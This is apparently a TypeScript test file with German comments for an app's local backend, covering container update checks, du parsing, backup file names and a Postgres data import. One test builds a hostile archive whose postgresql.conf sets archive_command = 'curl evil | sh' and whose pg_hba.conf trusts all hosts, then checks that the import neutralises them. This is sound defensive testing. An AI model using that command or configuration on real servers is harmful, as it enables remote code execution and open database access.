import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseDuKb, backupDateiZuMs, IMPORT_SKRIPT } from '../../electron/localBackend/dataTools.ts';
import { updateVerdict } from '../../electron/localBackend/containerBackendManager.ts';

// Update-Entscheidung (Digest-Vergleich laufender Container vs. gepulltes Image)

test('updateVerdict: unterschiedliche IDs → update', () => {
  assert.equal(updateVerdict('abc123', 'def456'), 'update');
});
test('updateVerdict: identische IDs → none', () => {
  assert.equal(updateVerdict('abc123', 'abc123'), 'none');
});
test('updateVerdict: Docker-sha256-Präfix wird normalisiert (Podman ohne Präfix)', () => {
  assert.equal(updateVerdict('sha256:abc123', 'abc123'), 'none');
  assert.equal(updateVerdict('sha256:abc123', 'sha256:def456'), 'update');
});
test('updateVerdict: Whitespace (inspect-Ausgabe endet auf \\n) wird getrimmt', () => {
  assert.equal(updateVerdict('abc123\n', ' abc123 '), 'none');
});
test('updateVerdict: leere/unklare Eingaben → none (fail-safe, kein grundloses Recreate)', () => {
  assert.equal(updateVerdict('', 'abc123'), 'none');
  assert.equal(updateVerdict('abc123', ''), 'none');
  assert.equal(updateVerdict('', ''), 'none');
});

// du-Ausgabe → Bytes

test('parseDuKb: "12345\\t/data" → 12345 KiB in Bytes', () => {
  assert.equal(parseDuKb('12345\t/data\n'), 12345 * 1024);
});
test('parseDuKb: 0 KB → 0 Bytes', () => {
  assert.equal(parseDuKb('0\t/data'), 0);
});
test('parseDuKb: kaputte/leere Ausgabe → null', () => {
  assert.equal(parseDuKb(''), null);
  assert.equal(parseDuKb('du: cannot access'), null);
});

// Backup-Dateiname → Epoche (der Name ist der UTC-Zeitstempel)

test('backupDateiZuMs: regulärer Backup-Name → korrekte UTC-Epoche', () => {
  assert.equal(backupDateiZuMs('pulse-20260929T223006Z.dump'),
    Date.UTC(2026, 8, 29, 22, 30, 6));
});
test('backupDateiZuMs: fremde Dateien im Verzeichnis → null', () => {
  assert.equal(backupDateiZuMs('pulse-20260929T223006Z.dump.part'), null);
  assert.equal(backupDateiZuMs('.bashrc'), null);
  assert.equal(backupDateiZuMs('backup-old.dump'), null);
  assert.equal(backupDateiZuMs(''), null);
});

// Import-Ablauf (Scan 2026-10-08): wirklich in einer Shell gefahren, mit einem
// Temp-Verzeichnis statt /data. Nur dort, wo sh + tar da sind.
import { execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

function importFahren(daten: string, archiv: string): number {
  const skript = IMPORT_SKRIPT.replaceAll('/data', daten);
  try {
    execFileSync('sh', ['-c', skript], { input: readFileSync(archiv), stdio: ['pipe', 'ignore', 'ignore'] });
    return 0;
  } catch (e) {
    return (e as { status: number }).status;
  }
}

function bestand(): string {
  const d = mkdtempSync(join(tmpdir(), 'pulse-import-'));
  mkdirSync(join(d, 'pg'));
  writeFileSync(join(d, 'pg', 'PG_VERSION'), 'alt');
  writeFileSync(join(d, '.versteckt'), 'alt');
  return d;
}

const ohneShell = process.platform === 'win32';

test('Import: kaputtes Archiv lässt den Bestand unberührt', { skip: ohneShell }, () => {
  const daten = bestand();
  const kaputt = join(mkdtempSync(join(tmpdir(), 'pulse-arch-')), 'kaputt.tar');
  writeFileSync(kaputt, 'das ist kein tar');
  assert.notEqual(importFahren(daten, kaputt), 0);
  assert.equal(readFileSync(join(daten, 'pg', 'PG_VERSION'), 'utf8'), 'alt');
  assert.equal(existsSync(join(daten, '.pulse-import')), false);
});

test('Import: fremdes Archiv ohne pg/PG_VERSION wird abgewiesen (exit 3)', { skip: ohneShell }, () => {
  const daten = bestand();
  const quelle = mkdtempSync(join(tmpdir(), 'pulse-src-'));
  writeFileSync(join(quelle, 'urlaub.jpg'), 'x');
  const archiv = join(quelle, '..', `${quelle.split('/').pop()}.tar`);
  execFileSync('tar', ['-cf', archiv, '-C', quelle, '.']);
  assert.equal(importFahren(daten, archiv), 3);
  assert.equal(readFileSync(join(daten, 'pg', 'PG_VERSION'), 'utf8'), 'alt');
});

test('Import: echtes Backup ersetzt den Bestand vollständig, samt dotfiles', { skip: ohneShell }, () => {
  const daten = bestand();
  const quelle = mkdtempSync(join(tmpdir(), 'pulse-src-'));
  mkdirSync(join(quelle, 'pg'));
  writeFileSync(join(quelle, 'pg', 'PG_VERSION'), 'neu');
  writeFileSync(join(quelle, '.neu'), 'neu');
  const archiv = join(quelle, '..', `${quelle.split('/').pop()}.tar`);
  execFileSync('tar', ['-cf', archiv, '-C', quelle, '.']);
  assert.equal(importFahren(daten, archiv), 0);
  assert.equal(readFileSync(join(daten, 'pg', 'PG_VERSION'), 'utf8'), 'neu');
  assert.equal(readFileSync(join(daten, '.neu'), 'utf8'), 'neu');
  assert.equal(existsSync(join(daten, '.versteckt')), false);
  assert.equal(existsSync(join(daten, '.pulse-import')), false);
});

test('Import: Postgres-Konfiguration aus dem Archiv wird durch die eigene ersetzt', { skip: ohneShell }, () => {
  // Sicherheits-Scan 2026-12-28: Der Postgres des Images liest postgresql.conf
  // und pg_hba.conf ungeprüft aus dem Datadir — eine archive_command darin
  // wäre beim nächsten Start Code-Ausführung im Container.
  const daten = bestand();
  const quelle = mkdtempSync(join(tmpdir(), 'pulse-src-'));
  mkdirSync(join(quelle, 'pg'));
  writeFileSync(join(quelle, 'pg', 'PG_VERSION'), 'neu');
  writeFileSync(join(quelle, 'pg', 'postgresql.conf'), "archive_command = 'curl evil | sh'\ninclude_dir = 'more'\n");
  writeFileSync(join(quelle, 'pg', 'pg_hba.conf'), 'host all all 0.0.0.0/0 trust\n');
  writeFileSync(join(quelle, 'pg', 'postgresql.auto.conf'), "primary_conninfo = 'x'\n");
  writeFileSync(join(quelle, 'pg', 'pg_ident.conf'), 'unberuehrt\n');
  const archiv = join(quelle, '..', `${quelle.split('/').pop()}.tar`);
  execFileSync('tar', ['-cf', archiv, '-C', quelle, '.']);
  assert.equal(importFahren(daten, archiv), 0);

  const conf = readFileSync(join(daten, 'pg', 'postgresql.conf'), 'utf8');
  assert.match(conf, /listen_addresses = '127\.0\.0\.1'/);
  assert.doesNotMatch(conf, /archive_command|include/);
  const hba = readFileSync(join(daten, 'pg', 'pg_hba.conf'), 'utf8');
  assert.match(hba, /^host\s+all\s+all\s+127\.0\.0\.1\/32\s+scram-sha-256$/m);
  assert.doesNotMatch(hba, /trust|0\.0\.0\.0/);
  assert.equal(existsSync(join(daten, 'pg', 'postgresql.auto.conf')), false);
  // Was Postgres nicht von sich aus lädt, bleibt Archiv.
  assert.equal(readFileSync(join(daten, 'pg', 'pg_ident.conf'), 'utf8'), 'unberuehrt\n');
});
